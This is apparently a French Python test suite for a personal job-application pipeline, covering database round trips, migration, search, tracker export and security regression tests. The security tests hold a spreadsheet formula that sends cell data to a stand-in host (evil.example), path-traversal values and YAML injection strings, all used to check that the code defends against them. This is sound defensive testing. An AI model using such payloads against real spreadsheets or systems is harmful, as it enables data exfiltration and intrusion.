"""Tests de pipeline.py et db.py sur des copies temporaires (jamais sur pipeline.db, state.json ni le tracker réels).

Lancer : py -3 pipeline/tests/test_pipeline.py (depuis Recherche) ou via pipeline/tests/run.py.
"""
import contextlib, importlib.util, io, json, os, shutil, sys, tempfile, unittest

HERE = os.path.dirname(os.path.abspath(__file__))
PIPE = os.path.dirname(HERE)
ROOT = os.path.dirname(PIPE)
REAL_DB = os.path.join(PIPE, 'pipeline.db')
_CFG = os.path.join(PIPE, 'utilisateur.json')
REAL_TRACKER = os.path.join(ROOT, (json.load(open(_CFG, encoding='utf-8-sig')).get('tracker') if os.path.exists(_CFG) else None)
                            or 'Recherche_Tracker.xlsx')
sys.path.insert(0, os.path.join(PIPE, 'scripts'))
import db  # noqa: E402


def load_module(tmp):
    spec = importlib.util.spec_from_file_location('pipeline_t', os.path.join(PIPE, 'scripts', 'pipeline.py'))
    m = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(m)
    m.PIPE = tmp
    m.DB = os.path.join(tmp, 'pipeline.db')
    m.STATE = os.path.join(tmp, 'state.json')
    m.ARCHIVE = os.path.join(tmp, 'state_archive.json')
    m.BASES = os.path.join(tmp, 'state_base.json')
    m.TRACKER = os.path.join(tmp, 'tracker.xlsx')
    return m


def quiet(f, *a):
    out = io.StringIO()
    with contextlib.redirect_stdout(out):
        f(*a)
    txt = out.getvalue()
    try:
        return json.loads(txt)
    except ValueError:
        return txt


def sample():
    return {
        'version': 1, 'max_no': 3, 'alias': {'P-9': '3'}, 'log': ['2026-11-24T10:00:00 a'], 'progress': [{'at': 'x', 'state': 'done'}],
        'responses': [{'thread': 't1', 'id': '1', 'company': 'A', 'type': 'refus', 'handled': True, 'extra_k': [1]}],
        'offers': {
            '1': {'id': '1', 'no': 1, 'company': 'A', 'role': 'Chef de projet', 'stage': 'Refus', 'status': 'Rejected', 'score': 71,
                  'applied_on': '2026-11-01', 'pipeline_managed': True, 'score_detail': [{'k': 'x', 'v': 0.5}],
                  'followups': [{'kind': 'J+5', 'due': '2026-11-06', 'done': True, 'done_on': '2026-11-06'}]},
            '2': {'id': '2', 'no': 2, 'company': 'B', 'role': 'Analyste', 'stage': 'Entretien', 'status': 'Interview', 'notes': None,
                  'job_ref': 123456789, 'applicants': '45', 'followups': [],
                  'interviews': [{'at': '2026-11-26T18:00', 'with': 'X', 'statut': 'prévu', 'lieu': 'Teams'}]},
            '3': {'id': '3', 'company': 'C', 'role': 'Responsable qualité', 'stage': 'Évalué', 'status': 'To review', 'score': 80, 'files': 'x.docx'},
            '4': {'id': '4', 'company': 'D', 'role': 'Comptable', 'stage': 'Prospect', 'status': 'To review'},
        },
    }


class DbTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.p = os.path.join(self.tmp, 't.db')

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_aller_retour_sans_perte(self):
        st = sample()
        db.save(self.p, st)
        back = db.load(self.p)
        back.pop('schema')
        self.assertEqual(back, st)
        self.assertEqual(list(back['offers']), list(st['offers']))  # ordre gardé

    def test_types_gardes(self):
        db.save(self.p, sample())
        o = db.load(self.p)['offers']
        self.assertIs(o['1']['pipeline_managed'], True)
        self.assertIs(o['1']['followups'][0]['done'], True)
        self.assertEqual(o['2']['job_ref'], 123456789)
        self.assertEqual(o['2']['applicants'], '45')
        self.assertIn('notes', o['2'])
        self.assertNotIn('notes', o['1'])
        self.assertEqual(o['2']['followups'], [])

    @unittest.skipUnless(os.path.exists(REAL_DB), 'pas de base réelle sur ce poste')
    def test_base_reelle(self):
        shutil.copy2(REAL_DB, self.p)
        st = db.load(self.p)
        db.save(self.p, st)
        self.assertEqual(db.load(self.p), st)


class PipelineTest(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.m = load_module(self.tmp)
        os.makedirs(os.path.join(self.tmp, 'drafts'))

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_migration_depuis_json(self):
        st = sample()
        active = {k: v for k, v in st['offers'].items() if v['stage'] not in ('Refus', 'Écartée')}
        archive = {k: v for k, v in st['offers'].items() if k not in active}
        with open(self.m.STATE, 'w', encoding='utf-8') as f:
            json.dump({**{k: v for k, v in st.items() if k != 'offers'}, 'offers': active}, f)
        with open(self.m.ARCHIVE, 'w', encoding='utf-8') as f:
            json.dump(archive, f)
        with open(self.m.BASES, 'w', encoding='utf-8') as f:
            json.dump({'1': {'no': 1}}, f)
        r = quiet(self.m.migrate)
        self.assertEqual(r['migre'], 4)
        self.assertFalse(os.path.exists(self.m.ARCHIVE))
        self.assertFalse(os.path.exists(self.m.BASES))
        got = self.m.load_state()['offers']
        self.assertEqual(set(got), {'1', '2', '3', '4'})
        self.assertNotIn('base', got['1'])
        mirror = json.load(open(self.m.STATE, encoding='utf-8'))
        self.assertEqual(set(mirror['offers']), {'2', '3', '4'})  # miroir : offres actives seulement
        self.assertEqual(mirror['archived_counts'], {'Refus': 1})
        self.assertTrue(any(f.startswith('pipeline_') for f in os.listdir(os.path.join(self.tmp, 'backups'))))

    def test_set_et_show(self):
        self.m.save_state(sample())
        quiet(self.m.set_fields, '2', ['next_action=Relancer X'])
        self.assertEqual(self.m.load_state()['offers']['2']['next_action'], 'Relancer X')

    def test_find(self):
        st = sample()
        st['offers']['3']['company'] = 'Société Zéphyr'
        st['offers']['3']['contacts_text'] = 'Alex Martin – Recruiter'
        self.m.save_state(st)
        r = quiet(self.m.find, ['zephyr'])
        self.assertEqual([x['id'] for x in r], ['3'])
        self.assertEqual(r[0]['stage'], 'Évalué')
        self.assertEqual([x['id'] for x in quiet(self.m.find, ['societe', 'MARTIN'])], ['3'])  # sans accents, tous les termes
        self.assertEqual([x['id'] for x in quiet(self.m.find, ['2'])], ['2'])  # id exact
        self.assertEqual(quiet(self.m.find, ['inconnu']), [])

    def test_entretiens_pour_cette_semaine(self):
        st = sample()
        t = self.m.today()
        st['offers']['2']['interviews'] = [
            {'at': (t + self.m.timedelta(days=2)).isoformat() + 'T18:00', 'with': 'X', 'statut': 'prévu'},
            {'at': (t - self.m.timedelta(days=3)).isoformat() + 'T10:00', 'with': 'Y'},
            {'at': (t - self.m.timedelta(days=40)).isoformat() + 'T10:00', 'with': 'Z', 'statut': 'fait'}]
        self.m.CANDIDATURES = os.path.join(self.tmp, 'Candidatures')
        os.makedirs(os.path.join(self.m.CANDIDATURES, 'B_Corp'))
        for n in ('Carte mentale B.html', 'Carte mentale B.pdf', 'Réponses entretien B.docx', 'CV.pdf'):
            open(os.path.join(self.m.CANDIDATURES, 'B_Corp', n), 'w').close()
        st['offers']['2']['folder'] = 'Candidatures/B_Corp/'
        rows = self.m.entretiens_rows(st)
        self.assertEqual([r['avec'] for r in rows], ['Y', 'X'])  # 40 jours : hors fenêtre ; ordre chronologique
        self.assertTrue(rows[0]['a_debriefer'])
        self.assertFalse(rows[1]['a_debriefer'])
        self.assertEqual(rows[1]['dossier'], 'Recherche/Candidatures/B_Corp')
        self.assertEqual(rows[1]['documents'], 'Carte mentale B.pdf | Réponses entretien B.docx')

    def test_check_data(self):
        st = sample()
        st['offers']['3']['stage'] = 'Inconnue'
        st['offers']['4']['no'] = 1  # numéro déjà porté par l'offre 1
        st['offers']['2']['interviews'][0]['at'] = 'mardi'
        self.m.save_state(st)
        r = quiet(self.m.check_data)
        self.assertFalse(r['ok'])
        txt = ' | '.join(r['problemes'])
        for attendu in ('étape inconnue', 'numéro de tracker 1', 'entretien sans date'):
            self.assertIn(attendu, txt)
        self.m.save_state(sample())
        self.assertTrue(quiet(self.m.check_data)['ok'])

    def test_restore(self):
        self.m.save_state(sample())  # crée aussi la copie du jour
        copie = next(f for f in os.listdir(os.path.join(self.tmp, 'backups')) if f.startswith('pipeline_'))
        quiet(self.m.set_fields, '2', ['next_action=Après la copie'])
        liste = quiet(self.m.restore)
        self.assertEqual(liste['copies'][0]['fichier'], copie)
        r = quiet(self.m.restore, copie)
        self.assertEqual(r['offres'], 4)
        self.assertNotIn('next_action', self.m.load_state()['offers']['2'])
        self.assertTrue(r['ancienne_base'].startswith('pipeline_avant-restore_'))
        with self.assertRaises(SystemExit):
            self.m.restore('absente.db')

    @unittest.skipUnless(os.path.exists(REAL_TRACKER), 'pas de tracker sur ce poste')
    def test_export_tracker(self):
        import openpyxl
        shutil.copy2(REAL_TRACKER, self.m.TRACKER)
        wb = openpyxl.load_workbook(self.m.TRACKER)
        ws = wb['Opportunities']
        for r in range(4, ws.max_row + 1):  # tracker vide de lignes pour un test maîtrisé
            for c in range(1, ws.max_column + 1):
                ws.cell(r, c).value = None
        wb.save(self.m.TRACKER)
        self.m.save_state(sample())
        r1 = quiet(self.m.sync)
        self.assertEqual(r1['tracker'], 'exporte')
        self.assertEqual(r1['lignes_ajoutees'], 3)  # 1, 2 et 3 (numéro attribué) ; le prospect 4 n'entre pas
        st = self.m.load_state()
        self.assertEqual(st['offers']['3']['no'], 3)
        self.assertNotIn('no', st['offers']['4'])
        self.assertEqual(quiet(self.m.sync)['tracker'], 'inchange')  # rien n'a changé : Excel pas ouvert
        quiet(self.m.set_fields, '2', ['next_action=Préparer le cas R&D'])
        r3 = quiet(self.m.sync)
        self.assertEqual((r3['tracker'], r3['cellules_ecrites']), ('exporte', 1))
        ws = openpyxl.load_workbook(self.m.TRACKER)['Opportunities']
        self.assertTrue(ws.protection.sheet)
        col = next(c for c in range(1, ws.max_column + 1) if ws.cell(3, c).value == 'Next action')
        row = next(r for r in range(4, ws.max_row + 1) if ws.cell(r, 1).value == 2)
        self.assertEqual(ws.cell(row, col).value, 'Préparer le cas R&D')


class JsonTest(unittest.TestCase):
    def test_ecriture_sautee_si_identique(self):
        tmp = tempfile.mkdtemp()
        try:
            m = load_module(tmp)
            p = os.path.join(tmp, 'x.json')
            self.assertTrue(m._write_json(p, {'a': 'é'}))
            self.assertFalse(m._write_json(p, {'a': 'é'}))
            with open(p, encoding='utf-8') as f:
                self.assertEqual(f.read(), '{"a":"é"}')
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class ExportTest(unittest.TestCase):
    def test_prospect_sans_entreprise_visible(self):
        tmp = tempfile.mkdtemp()
        try:
            m = load_module(tmp)
            st = sample()
            st['progress'] = [{'at': '2026-11-30T10:00:00', 'state': 'done', 'step': '1/8 Prospection'}]
            st['offers']['5'] = {'id': '5', 'role': 'Chef de projet', 'stage': 'Prospect', 'country': 'Pays A'}
            m.save_state(st)
            quiet(m.export_dashboard)
            rows = json.load(open(os.path.join(tmp, 'dashboard', 'pipeline.json'), encoding='utf-8'))
            r = [x for x in rows if x.get('table') == 'offre' and x.get('id') == '5']
            self.assertEqual(len(r), 1)
            self.assertEqual(r[0]['entreprise'], '(entreprise inconnue)')
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class PrefiltreTest(unittest.TestCase):
    def test_pays_exclus_sauf_secteur(self):
        tmp = tempfile.mkdtemp()
        try:
            m = load_module(tmp)
            rules = {'pays_exclus': ['Pays B'],
                     'pays_exclus_sauf': {'pays': ['Pays A', 'Country A'], 'mots': ['secteur x', 'domaine y']}}
            r = m.prefilter_reason
            self.assertIsNone(r({'role': 'Analyste secteur X', 'country': 'Pays A'}, rules))
            self.assertIsNone(r({'role': 'Analyste', 'country': 'Country A', 'company': 'Acme Domaine Y'}, rules))
            self.assertIn('hors secteur', r({'role': 'Analyste', 'country': 'Pays A', 'company': 'Exemple SA'}, rules))
            self.assertIn('pays exclu', r({'role': 'Analyste secteur X', 'country': 'Pays B'}, rules))
            self.assertIsNone(r({'role': 'Analyste', 'country': 'Pays C'}, rules))
        finally:
            shutil.rmtree(tmp, ignore_errors=True)


class SecuriteTest(unittest.TestCase):
    """Pentest du 03/12/2026 : chaque faille corrigée reste corrigée."""

    def setUp(self):
        self.tmp = tempfile.mkdtemp()
        self.m = load_module(self.tmp)

    def tearDown(self):
        shutil.rmtree(self.tmp, ignore_errors=True)

    def test_formule_excel_neutralisee(self):
        from openpyxl import Workbook
        c = Workbook().active['A1']
        self.m._set_cell(c, self.m._cell('company', '=WEBSERVICE("http://evil.example/?d="&C5)'))
        self.assertEqual(c.data_type, 's')
        self.m._set_cell(c, '+33 6 00 00 00 00')
        self.assertEqual(c.data_type, 's')

    def test_caracteres_de_controle_retires(self):
        self.assertEqual(self.m._cell('notes', 'abc\x0bdef\x00'), 'abc def ')
        self.assertEqual(len(self.m._cell('notes', 'x' * 40000)), 32767)

    def test_set_refuse_id_et_no(self):
        self.m.save_state(sample())
        for p in ('id=../../Candidatures', 'no=1'):
            with self.assertRaises(SystemExit):
                quiet(self.m.set_fields, '3', [p])

    def test_candidats_sans_cles_reservees(self):
        for k in ('id', 'no', 'interviews', 'stage', 'status', 'approche_directe', 'no_tracker', 'followups'):
            self.assertIn(k, self.m.RESERVED_KEYS)

    def test_dossier_reste_sous_candidatures(self):
        for f in ('C:/Users', 'Candidatures/../..', '../x'):
            self.assertEqual(self.m.dossier_candidature({'folder': f, 'company': ''}), '')

    def test_geo_injection_yaml(self):
        import geo
        self.assertEqual(geo._q('a\n# <<< b\n"c"'), '"a\\n# <<< b\\n\\"c\\""')
        idx = {'pays': {'FR': {'continent': 'europe'}}, 'regions': {}}
        for bad in ({'sauvegarde_le': 'x\neliminatoires: []'}, {'continents': {'europe\nx: 1': 1}}, {'pays': {'FR': 'haut'}},
                    {'pays': {'FR': True}}):
            sel = {'continents': {}, 'pays': {}, 'regions': {}, 'sauvegarde_le': '2026-12-03T09:50:00.000Z', **bad}
            with self.assertRaises(SystemExit):
                geo._normaliser(sel, idx)
        geo._normaliser({'continents': {'europe': 1}, 'pays': {'FR': 0.8}, 'regions': {}, 'sauvegarde_le': '2026-12-03T09:50:00.000Z'}, idx)

    def test_geo_controle_avant_ecriture(self):
        import geo
        old = 'eliminatoires: [USA]\ncriteres:\n  geographie: {poids: 15}\n  role: {poids: 25}\ngeographie_zones: {pays: {}}\n'
        geo.controler(old, old.replace('poids: 15', 'poids: 15, bareme: {}').replace('pays: {}', 'pays: {FR: 1.0}'))
        for new in (old.replace('[USA]', '[]'), old.replace('poids: 25', 'poids: 0'), old + 'x: [\n'):
            with self.assertRaises(SystemExit):
                geo.controler(old, new)

    def test_geo_limite_de_debit(self):
        sys.path.insert(0, os.path.join(PIPE, 'scripts'))
        import mcp_geo
        mcp_geo.APPELS.clear()
        self.assertFalse(mcp_geo.trop_frequent(1000))
        self.assertTrue(mcp_geo.trop_frequent(1002))
        for i in range(1, mcp_geo.MAX_HEURE):
            mcp_geo.trop_frequent(1000 + 10 * i)
        self.assertTrue(mcp_geo.trop_frequent(1000 + 10 * mcp_geo.MAX_HEURE))
        self.assertFalse(mcp_geo.trop_frequent(1000 + 3700))
        mcp_geo.APPELS.clear()


PAGES = [os.path.join(PIPE, *p) for p in (('dashboard', 'index.html'), ('artefacts', 'geographie', 'index.html'),
                                           ('docs', 'guide-pipeline-emploi.html'))]


@unittest.skipUnless(shutil.which('node'), 'node absent : syntaxe des pages non vérifiée')
class PagesTest(unittest.TestCase):
    """Syntaxe JavaScript des trois pages claude.ai : une erreur bloque tout le script de la page."""
    def test_scripts_des_pages(self):
        import re, subprocess
        for page in PAGES:
            with self.subTest(page=os.path.relpath(page, PIPE)):
                self.assertTrue(os.path.exists(page), 'page absente')
                html = io.open(page, encoding='utf-8').read()
                code = '\n'.join(re.findall(r'<script(?![^>]*\bsrc=)[^>]*>(.*?)</script>', html, re.S | re.I))
                self.assertTrue(code.strip(), 'aucun script dans la page')
                fd, js = tempfile.mkstemp(suffix='.js')
                try:
                    with os.fdopen(fd, 'w', encoding='utf-8') as f:
                        f.write(code)
                    r = subprocess.run(['node', '--check', js], capture_output=True, text=True, encoding='utf-8', errors='replace')
                    self.assertEqual(r.returncode, 0, r.stderr.strip()[-800:])
                finally:
                    os.remove(js)


if __name__ == '__main__':
    unittest.main(verbosity=1)
